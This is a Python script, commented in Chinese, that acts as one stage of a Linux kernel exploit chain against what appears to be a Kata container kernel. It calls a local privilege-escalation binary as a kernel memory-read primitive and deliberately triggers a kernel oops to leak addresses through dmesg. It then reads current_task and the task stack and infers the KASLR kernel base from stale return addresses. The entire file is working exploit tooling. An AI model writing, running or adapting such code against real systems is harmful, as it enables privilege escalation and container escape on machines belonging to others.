#!/usr/bin/env python3
"""本次启动的 KASLR 自举：dmesg 取 percpu 基址 -> 读 irq_stack_backing_store
-> 用栈上过期返回地址 + 符号表反推 _text 基址（2MB 对齐 + 镜像头校验）。"""
import os, re, struct, subprocess, sys

POC = "/home/user/Doubao/chats/38460098737462530/kata-kernel-dump/poc"
LPE = POC + "/bin/lpe2"
DUMP = "/home/user/Doubao/chats/38460098737462530/kata-kernel-dump/target_dump"
KIMG = DUMP + "/kimage.full.bin"
SYMS = DUMP + "/symbols/symbols.runtime.map"
OLD_BASE = 0xffff87ff81000000          # symbols.runtime.map 的快照基址
HDR = b"\xfc\x0f\x01\x15\xa0\x2b\x26\x03"
PCPU_HOT_OFF = 0x31f80                 # BTF: pcpu_hot.current_task
task_stack_off = 32                    # task_struct.stack

def dmesg():
    return subprocess.run("dmesg", shell=True, capture_output=True, text=True).stdout

def dump(anchor, base, ln, out):
    env = dict(os.environ, ALLUPD=hex(anchor), MODE="dump", DUMP_BASE=hex(base),
               DUMP_LEN=str(ln), GAP_SKIP=str(ln), OUTFILE=out)
    for _ in range(2):
        if os.path.exists(out): os.remove(out)
        subprocess.run([LPE], cwd=POC, env=env, capture_output=True, timeout=120)
        if os.path.exists(out):
            d = open(out, "rb").read()
            if d: return d
    return b""

def anchors(text, percpu=0):
    """从 dmesg 里挑可当读通道锚点的地址：排除镜像静态段和 percpu 自身。"""
    out, seen = [], set()
    for x in re.findall(r"\bffff[0-9a-f]{10,12}\b", text):
        v = int(x, 16)
        if not (0xffff800000000000 <= v < 0xffffff0000000000):   # 只要内核区
            continue
        if v >= 0xffffffff00000000:                               # 排除镜像静态段
            continue
        if percpu and abs(v - percpu) < 0x400000:                 # 排除 percpu 自身
            continue
        v &= ~0xffff
        if v not in seen:
            seen.add(v); out.append(v)
    return out

def q(anchor, addr):
    d = dump(anchor, addr, 8, "/tmp/q.bin")
    return struct.unpack("<Q", d[:8])[0] if len(d) >= 8 else 0

def main():
    t = dmesg()
    gs = re.search(r"GS:(ffff[0-9a-f]+)", t)
    anc0 = anchors(t)
    if not gs or not anc0:                      # 缺 GS 或缺堆锚点 -> 打一次靶向 oops
        print("[*] 缺 percpu/锚点，制造一次靶向 oops ...")
        subprocess.run([LPE], cwd=POC, env=dict(os.environ, MODE="lpe", STAGE="probe"),
                       capture_output=True, timeout=60)
        t = dmesg(); gs = re.search(r"GS:(ffff[0-9a-f]+)", t)
    if not gs: print("[!] 拿不到 percpu 基址"); return 1
    percpu = int(gs.group(1), 16)
    print("[*] percpu 基址 = %016x" % percpu)

    anc = anchors(t, percpu)
    if not anc:
        print("[*] 仍无锚点，再打一次 oops ...")
        subprocess.run([LPE], cwd=POC, env=dict(os.environ, MODE="lpe", STAGE="probe"),
                       capture_output=True, timeout=60)
        anc = anchors(dmesg(), percpu)
    if not anc: print("[!] 没有可用的直接映射锚点"); return 1
    anchor = anc[0]; print("[*] 锚点 = %016x (%d 个候选)" % (anchor, len(anc)))

    cur = 0
    for a in anc[:8]:
        v = q(a, percpu + PCPU_HOT_OFF)
        if 0xffff800000000000 <= v < 0xffffff0000000000:
            anchor, cur = a, v
            print("[*] 可用锚点 = %016x" % a)
            break
    if not cur:
        print("[!] 读 current_task 失败"); return 1
    print("[*] current_task = %016x" % cur)
    stkp = q(anchor, cur + task_stack_off)
    print("[*] task->stack  = %016x" % stkp)
    if not stkp: return 1

    offs = set()
    for line in open(SYMS, errors="ignore"):
        p_ = line.split()
        if len(p_) < 3: continue
        try: a = int(p_[0], 16) if p_[0].startswith("ffff") else int(p_[2], 16)
        except ValueError: continue
        if a >= OLD_BASE: offs.add(a - OLD_BASE)
    print("[*] 符号偏移 %d 个" % len(offs))

    # 关键约束：slide 恒为 4GB 的整数倍 -> _text 低 32 位固定 0x81000000
    for zone in (0x3000, 0x2000, 0x1000):
        d = dump(anchor, stkp + zone, 4096, "/tmp/stk.bin")
        if len(d) < 512: continue
        cands = {}
        for i in range(0, len(d) - 8, 8):
            v = struct.unpack_from("<Q", d, i)[0]
            if not (0xffff800000000000 <= v < 0xffffffffffffffff): continue
            b = (v & ~0xffffffff) | 0x81000000
            off = v - b
            if 0 <= off < 0x2500000:
                cands[b] = cands.get(b, 0) + 1
        if not cands: continue
        print("[*] zone %#x 候选: %s" % (zone, " ".join(hex(k) for k in list(cands)[:3])))
        for b, n in sorted(cands.items(), key=lambda kv: -kv[1])[:3]:
            if dump(anchor, b, 32, "/tmp/vh.bin")[:len(HDR)] == HDR:
                print("[+] BASE=%016x  (zone %#x, %d 条返回地址支持)" % (b, zone, n)); return 0
    print("[!] 未确认"); return 1

sys.exit(main())
